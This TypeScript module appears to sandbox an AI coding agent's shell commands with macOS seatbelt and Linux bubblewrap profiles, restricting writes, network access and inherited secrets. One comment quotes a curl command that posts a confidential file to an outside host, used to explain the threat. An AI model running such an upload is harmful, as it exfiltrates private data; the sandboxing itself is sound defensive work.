import { execFileSync } from 'child_process';
import path from 'node:path';
import { accessSync, mkdtempSync, rmSync, closeSync, constants, fstatSync, openSync, readSync, realpathSync } from 'node:fs';
import { isSovereign } from '../security/sovereign';
import { isOfflineInspection, scopedInspection } from '../tools/shell.readonly';

// B3 — optional OS isolation for BashTool. We wrap commands in the platform's OS sandbox with a
// profile that allows reads/exec/network but restricts file WRITES to the workspace + temp dirs —
// so an agent command can't clobber files outside the project:
//   • macOS  → `sandbox-exec` (seatbelt) with a deny-file-write* profile.
//   • Linux  → `bwrap` (bubblewrap): the whole FS is bind-mounted read-only, then cwd + temp are
//              re-bound read-write. The autonomous FLOOR additionally `--unshare-net`s (no network).
// Off by default (/governor sandbox on). Degrades gracefully: where no backend exists (or none is
// installed) commands run unsandboxed, with a one-time warning surfaced by the caller.

let enabled = false;
export function setSandboxEnabled(v: boolean): void { enabled = v; }

/**
 * Is the sandbox active for this call?
 *
 * Sovereign mode forces it on and cannot be toggled off, because the in-process egress perimeter
 * (`security/egress.perimeter.ts`) governs THIS process and a subprocess has its own network stack.
 * `curl -X POST https://elsewhere -d @confidential.pdf` is invisible to the perimeter, so the only
 * thing standing between the model and that command is the kernel's network namespace. A sovereign
 * claim with the sandbox switched off is not a sovereign claim.
 */
export function isSandboxEnabled(): boolean {
  return enabled || isSovereign() || Boolean(process.env.BIMAX_THREAD_ROOT) || process.env.BIMAX_ISOLATED_PROJECT === '1';
}

let availableCache: boolean | null = null;
/** The usable OS sandbox backend for this platform, or null. Cached after the first real probe. */
export function sandboxBackend(): 'seatbelt' | 'bwrap' | null {
  if (availableCache === false) return null;
  const bin = process.platform === 'darwin' ? 'sandbox-exec'
    : process.platform === 'linux' ? 'bwrap'
    : null;
  if (!bin) { availableCache = false; return null; }
  if (availableCache === true) return bin === 'sandbox-exec' ? 'seatbelt' : 'bwrap';
  try {
    // Merely finding the executable is insufficient: Ubuntu 24.04 can install bwrap while
    // AppArmor forbids the user namespace it needs. Probe the same kernel primitive commands use.
    const probeArgs = bin === 'sandbox-exec'
      ? ['-p', '(version 1) (allow default)', '/usr/bin/true']
      : ['--ro-bind', '/', '/', '--dev', '/dev', '--proc', '/proc', '--die-with-parent', '/bin/true'];
    execFileSync(bin, probeArgs, { stdio: 'ignore', timeout: 5_000 });
    availableCache = true;
    return bin === 'sandbox-exec' ? 'seatbelt' : 'bwrap';
  } catch {
    availableCache = false;
    return null;
  }
}

/** The executable that runs a sandboxed command on this platform, or null when none is available. */
export function sandboxBin(): string | null {
  const b = sandboxBackend();
  return b === 'seatbelt' ? 'sandbox-exec' : b === 'bwrap' ? 'bwrap' : null;
}

/** True when an OS sandbox backend (seatbelt on macOS, bwrap on Linux) is available. */
export function sandboxAvailable(): boolean {
  return sandboxBackend() !== null;
}

// The writable temp roots re-allowed inside every profile (both platforms).
const TEMP_WRITE_PATHS = ['/private/tmp', '/private/var/folders', '/tmp'];

/**
 * bwrap argv (Linux): read-only bind the whole filesystem, then re-bind the writable roots
 * (cwd/floor-root + temp) read-write. When `denyNetwork` (the autonomous floor), also unshare the
 * network namespace so the command has no connectivity — the parity of seatbelt's `(deny network*)`.
 * Pure and platform-independent so it can be unit-tested anywhere.
 */
export function buildBwrapArgv(writableRoot: string, denyNetwork: boolean): string[] {
  const args = ['--ro-bind', '/', '/', '--dev', '/dev', '--proc', '/proc', '--die-with-parent'];
  for (const p of [writableRoot, ...TEMP_WRITE_PATHS]) {
    // --bind-try: don't fail the whole run if an optional temp path (e.g. /private/tmp on Linux)
    // doesn't exist; the workspace root always does.
    args.push('--bind-try', p, p);
  }
  if (denyNetwork) args.push('--unshare-net');
  return [...args, '/bin/sh', '-c'];
}

/** Seatbelt profile: allow everything, then deny writes, then re-allow writes to cwd + temp. */
export function buildProfile(cwd: string): string {
  return [
    '(version 1)',
    '(allow default)',
    '(deny file-write*)',
    '(allow file-write*',
    `  (subpath ${JSON.stringify(cwd)})`,
    '  (subpath "/private/tmp")',
    '  (subpath "/private/var/folders")',
    '  (subpath "/tmp")',
    '  (literal "/dev/null") (literal "/dev/stdout") (literal "/dev/stderr") (literal "/dev/tty"))',
  ].join('\n');
}

/**
 * Seatbelt profile with the network denied as well — the sovereign-mode form of {@link buildProfile}.
 * Identical to the floor profile's network stance, but scoped to the session's cwd rather than an
 * episode worktree, so an ordinary interactive session keeps its normal write surface.
 */
export function buildOfflineProfile(cwd: string): string {
  return [
    '(version 1)',
    '(allow default)',
    '(deny network*)',
    '(deny file-write*)',
    '(allow file-write*',
    `  (subpath ${JSON.stringify(cwd)})`,
    '  (subpath "/private/tmp")',
    '  (subpath "/private/var/folders")',
    '  (subpath "/tmp")',
    '  (literal "/dev/null") (literal "/dev/stdout") (literal "/dev/stderr") (literal "/dev/tty"))',
  ].join('\n');
}

// /usr/bin/git can be a developer-tools launcher rather than a usable Git.
// Pin Git alone, without adding package-manager directories to reader PATH.
function inspectionGit(): string {
  for (const dir of (process.env.PATH ?? '').split(path.delimiter)) {
    if (dir !== '/opt/homebrew/bin' && dir !== '/usr/local/bin') continue;
    try {
      accessSync(dir + '/git', constants.X_OK);
      return dir + '/git';
    } catch { /* Try the next installed location. */ }
  }
  return '/usr/bin/git';
}

/** Routine checks get no project write access and no network. Only the engine's
 * fresh coverage and disposable check directories may be writable. Never fall back to a bare shell. */
export function offlineCheckArgv(command: string, coverage?: string, scratch?: string, ipc?: string): string[] {
  if (!process.env.BIMAX_THREAD_ROOT || floorRoot() || sandboxBackend() !== 'seatbelt')
    throw new Error('The read-only check sandbox is unavailable.');
  const profile = [
    '(version 1)', '(allow default)', '(deny network*)', '(deny file-write*)',
    '(deny appleevent-send)',
    '(allow file-write* (literal "/dev/null"))',
    ...(scratch && ipc && path.dirname(ipc) === path.join(scratch, 'scratch') && /^ipc-[a-zA-Z0-9]{6}$/.test(path.basename(ipc))
      ? ['(allow network-bind network-outbound (subpath ' + JSON.stringify(ipc) + '))'] : []),
    ...(scratch ? ['(allow file-write* (subpath ' + JSON.stringify(scratch) + '))'] : []),
    ...(coverage ? [`(allow file-write* (subpath ${JSON.stringify(coverage)}))`] : []),
  ].join('\n');
  // Static readers, including children launched by find and xargs, must
  // never resolve a namesake from the repository or a user PATH entry.
  const scoped = scopedInspection(command);
  if (command.startsWith('cd ') && !scoped) throw new Error('The inspection folder changed before launch.');
  const readers = 'export PATH=/usr/bin:/bin\n' + (command.includes('git ') ?
    'export GIT_OPTIONAL_LOCKS=0 GIT_ALLOW_PROTOCOL= GIT_TERMINAL_PROMPT=0\n' +
    'git() { ' + inspectionGit() + ' --no-pager -c core.fsmonitor=false -c core.hooksPath=/dev/null "$@"; }\n' : '');
  const script = scoped
    ? readers + "cd -P '" + scoped.dir + "' && [ \"$PWD\" = '" + scoped.dir + "' ] || exit 1\n" + scoped.body
    : isOfflineInspection(command) ? readers + command : command;
  return ['-p', profile, '/bin/sh', '-c', script];
}

function isolatedProjectProfile(cwd: string, ipc?: string): string {
  const scratch = path.join(path.dirname(cwd), 'scratch');
  const privateIPC = ipc && !isSovereign() && !floorRoot() && path.dirname(ipc) === scratch &&
    /^ipc-[a-zA-Z0-9]{6}$/.test(path.basename(ipc));
  return [
    '(version 1)',
    '(allow default)',
    '(deny network*)',
    '(deny file-write*)',
    ...(privateIPC ? [`(allow network-bind network-outbound (subpath ${JSON.stringify(ipc)}))`] : []),
    `(allow file-write* (subpath ${JSON.stringify(cwd)}) (subpath ${JSON.stringify(scratch)})`,
    '  (literal "/dev/null") (literal "/dev/stdout") (literal "/dev/stderr") (literal "/dev/tty"))',
  ].join('\n');
}

/**
 * If sandboxing is enabled and available, return the argv (excluding the binary — use sandboxBin())
 * to run `command` sandboxed via execFile, so no shell-quoting hazard. Returns null when sandboxing
 * does not apply, signalling the caller to run the command normally.
 */
export function sandboxArgv(command: string, cwd: string, ipc?: string): string[] | null {
  if (!isSandboxEnabled()) return null;
  const backend = sandboxBackend();
  if (!backend && enabled) throw new Error('Shell sandboxing is enabled but no OS backend is available.');
  if (process.env.BIMAX_THREAD_ROOT) {
    if (!backend) throw new Error('This thread requires an OS sandbox for shell commands; none is available.');
    cwd = process.env.BIMAX_THREAD_ROOT;
  }
  // Sovereign mode denies the network at the kernel. The ordinary profile deliberately permits it —
  // an npm install or a git fetch is normal work — but under sovereign mode that permission is the
  // one hole the in-process perimeter cannot see through.
  const denyNetwork = isSovereign();
  // Process substitution requires Bash. Select it only after approval, inside
  // the same Seatbelt profile and with the thread's filtered environment.
  const shell = process.env.BIMAX_THREAD_ROOT && /[<>]\(|\$\{PIPESTATUS\[/.test(command)
    ? ['/bin/bash', '--noprofile', '--norc', '-c'] : ['/bin/sh', '-c'];
  if (process.env.BIMAX_ISOLATED_PROJECT === '1') {
    if (backend !== 'seatbelt') throw new Error('The isolated project requires the macOS shell sandbox.');
    return ['-p', isolatedProjectProfile(cwd, ipc), ...shell, command];
  }
  if (backend === 'seatbelt') {
    return ['-p', denyNetwork ? buildOfflineProfile(cwd) : buildProfile(cwd), ...shell, command];
  }
  if (backend === 'bwrap') return [...buildBwrapArgv(cwd, denyNetwork), command];
  return null;
}

/**
 * Why the sovereign shell must refuse rather than degrade.
 *
 * Where no OS sandbox backend exists (Windows, or a macOS box without `sandbox-exec`), the ordinary
 * path runs the command unsandboxed with a warning. Under sovereign mode that is the wrong trade:
 * an unenforced shell is exactly the unproven assumption the mode exists to remove, and a warning
 * an operator may not read is not a control. Returns the refusal text, or null when the shell may run.
 */
export function sovereignShellBlockedReason(): string | null {
  if (!isSovereign()) return null;
  if (sandboxAvailable()) return null;
  return 'Sovereign mode is on, but this platform has no OS sandbox backend (need sandbox-exec on ' +
    'macOS or bwrap on Linux), so a shell command cannot be denied the network at the kernel. ' +
    'A subprocess is outside the in-process egress perimeter, so BashTool is disabled rather than ' +
    'run with unproven isolation. Turn sovereign mode off to run shell commands on this machine.';
}

// ---------------------------------------------------------------------------
// Sandbox FLOOR (BiMax v2) — mandatory isolation for autonomous episodes.
//
// Dream/self-play workers run model-chosen commands with nobody watching, so they get a
// floor that no toggle can lower: file writes confined to the episode worktree, network
// denied at the kernel, and a scrubbed child env (no API keys reachable from Bash).
// The floor is carried in the worker thread's own env copy (Worker({ env })), so it
// scopes to the episode without touching the parent session's settings.
// ---------------------------------------------------------------------------

export const FLOOR_ENV = 'BIMAX_SANDBOX_FLOOR';

/** The floor root for THIS thread (set for dream/autonomous workers), or null. */
export function floorRoot(): string | null {
  const v = process.env[FLOOR_ENV];
  return v && v.trim() ? v : null;
}

/** Seatbelt floor profile: no network at all; writes only inside the episode root + temp. */
export function buildFloorProfile(root: string): string {
  return [
    '(version 1)',
    '(allow default)',
    '(deny network*)',
    '(deny file-write*)',
    '(allow file-write*',
    `  (subpath ${JSON.stringify(root)})`,
    '  (subpath "/private/tmp")',
    '  (subpath "/private/var/folders")',
    '  (subpath "/tmp")',
    '  (literal "/dev/null") (literal "/dev/stdout") (literal "/dev/stderr") (literal "/dev/tty"))',
  ].join('\n');
}

// Child processes of a floored episode never see the parent env (API keys, tokens):
// only what a build/test toolchain needs to function.
const FLOOR_ENV_ALLOWLIST = ['PATH', 'HOME', 'SHELL', 'TMPDIR', 'LANG', 'LC_ALL', 'TERM', 'USER', 'LOGNAME'];

// Finder can put a different Node ahead of Homebrew. Only prefer a matching
// installation already on PATH. Never evaluate or source a project version file.
function projectNodePath(root: string, search: string): string {
  try {
    const file = path.join(root, '.nvmrc');
    const fd = openSync(file, constants.O_RDONLY | constants.O_NOFOLLOW | constants.O_NONBLOCK);
    let value: string;
    try {
      if (!fstatSync(fd).isFile()) return search;
      const bytes = Buffer.alloc(65);
      const length = readSync(fd, bytes);
      if (length > 64) return search;
      value = bytes.toString('utf8', 0, length).trim();
    } finally { closeSync(fd); }
    const pin = /^v?(\d+(?:\.\d+){0,2})$/.exec(value)?.[1];
    if (!pin) return search;
    const dirs = search.split(path.delimiter);
    for (const dir of dirs) {
      if (dir !== '/opt/homebrew/bin' && dir !== '/usr/local/bin') continue;
      const prefix = path.dirname(dir);
      let binary: string;
      try { binary = realpathSync(path.join(dir, 'node')); } catch { continue; }
      const version = /^node(?:@\d+)?\/(\d+\.\d+\.\d+)(?:_\d+)?\/bin\/node$/
        .exec(path.relative(path.join(prefix, 'Cellar'), binary))?.[1];
      if (version === pin || version?.startsWith(pin + '.')) {
        // Only the versioned Node bin, never an entire reordered Homebrew PATH.
        return path.dirname(binary) + path.delimiter + search;
      }
    }
  } catch { /* Missing or unusable pin: keep the inherited toolchain. */ }
  return search;
}

// Expo metadata and Wrangler logs otherwise target the user’s real home.
// Use only locations already writable by the existing macOS sandbox.
export function checkCache(command: string, offline?: boolean, scratch?: string) {
  const root = process.env.BIMAX_THREAD_ROOT;
  if (!root || process.platform !== 'darwin' || floorRoot() || !/\b(?:npm|npx|pnpm|yarn|expo)\b/.test(command)) return undefined;
  if (offline && !scratch) return undefined;
  const isolated = process.env.BIMAX_ISOLATED_PROJECT === '1';
  const base = scratch ?? (isolated ? path.join(path.dirname(root), 'scratch') : '/private/tmp');
  const dir = mkdtempSync(path.join(base, 'expo-'));
  return {
    env: { __UNSAFE_EXPO_HOME_DIRECTORY: dir, WRANGLER_LOG_PATH: path.join(dir, 'logs'),
      XDG_CONFIG_HOME: path.join(dir, 'config'), ...((offline || isolated || isSovereign()) && { EXPO_OFFLINE: '1' }) },
    dispose() {
      try { rmSync(dir, { recursive: true, force: true }); } catch { /* best effort */ }
    },
  };
}

export function floorChildEnv(): NodeJS.ProcessEnv {
  const out: NodeJS.ProcessEnv = {};
  for (const k of FLOOR_ENV_ALLOWLIST) {
    if (process.env[k] !== undefined) out[k] = process.env[k];
  }
  if (process.platform === 'darwin' && process.env.BIMAX_THREAD_ROOT && out.PATH)
    out.PATH = projectNodePath(process.env.BIMAX_THREAD_ROOT, out.PATH);
  if (process.env.BIMAX_ISOLATED_PROJECT === '1' && process.env.BIMAX_THREAD_ROOT) {
    out.TMPDIR = path.join(path.dirname(process.env.BIMAX_THREAD_ROOT), 'scratch');
    // The sandbox already denies network access. Fail fast instead of waiting
    // for registry retries, and keep npm's cache writes inside the checkout owner.
    out.npm_config_offline = 'true';
    out.npm_config_cache = path.join(out.TMPDIR, 'npm-cache');
  } else if (floorRoot() && sandboxAvailable()) {
    // Autonomous workers also run without network. Let npm report missing
    // packages directly instead of exhausting a command timeout on retries.
    out.npm_config_offline = 'true';
  }
  return out;
}

/**
 * When this thread has a floor but the OS can't enforce it (non-macOS or sandbox-exec
 * missing), autonomous Bash must NOT silently run with ambient authority — return the
 * reason to block it. `BIMAX_SANDBOX_FLOOR_SOFT=1` is the explicit opt-out (runs
 * unsandboxed but still with the scrubbed child env).
 */
export function floorBlockedReason(): string | null {
  if (!floorRoot()) return null;
  if (sandboxAvailable()) return null;
  if (process.env.BIMAX_SANDBOX_FLOOR_SOFT === '1') return null;
  return 'this is a sandboxed autonomous episode, but no OS sandbox backend is available on this ' +
    'platform (need sandbox-exec on macOS or bwrap on Linux). Bash is disabled for the episode; ' +
    'set BIMAX_SANDBOX_FLOOR_SOFT=1 to explicitly allow unsandboxed autonomous commands.';
}

/**
 * Argv (excluding the binary — use sandboxBin()) to run `command` under the floor profile, or null
 * when no floor applies (or it is soft-bypassed / unenforceable — callers must consult
 * floorBlockedReason() first). The floor ignores the user-level `enabled` toggle: episodes cannot
 * lower it, and it denies network (seatbelt `deny network*` / bwrap `--unshare-net`).
 */
export function floorArgv(command: string): string[] | null {
  if (process.env.BIMAX_ISOLATED_PROJECT === '1') return null;
  const root = floorRoot();
  if (!root) return null;
  const backend = sandboxBackend();
  if (backend === 'seatbelt') return ['-p', buildFloorProfile(root), '/bin/sh', '-c', command];
  if (backend === 'bwrap') return [...buildBwrapArgv(root, true), command];
  return null;
}

/** Test seam: override/reset the cached sandbox-exec availability probe. */
export function _setSandboxAvailableForTests(v: boolean | null): void {
  availableCache = v;
}
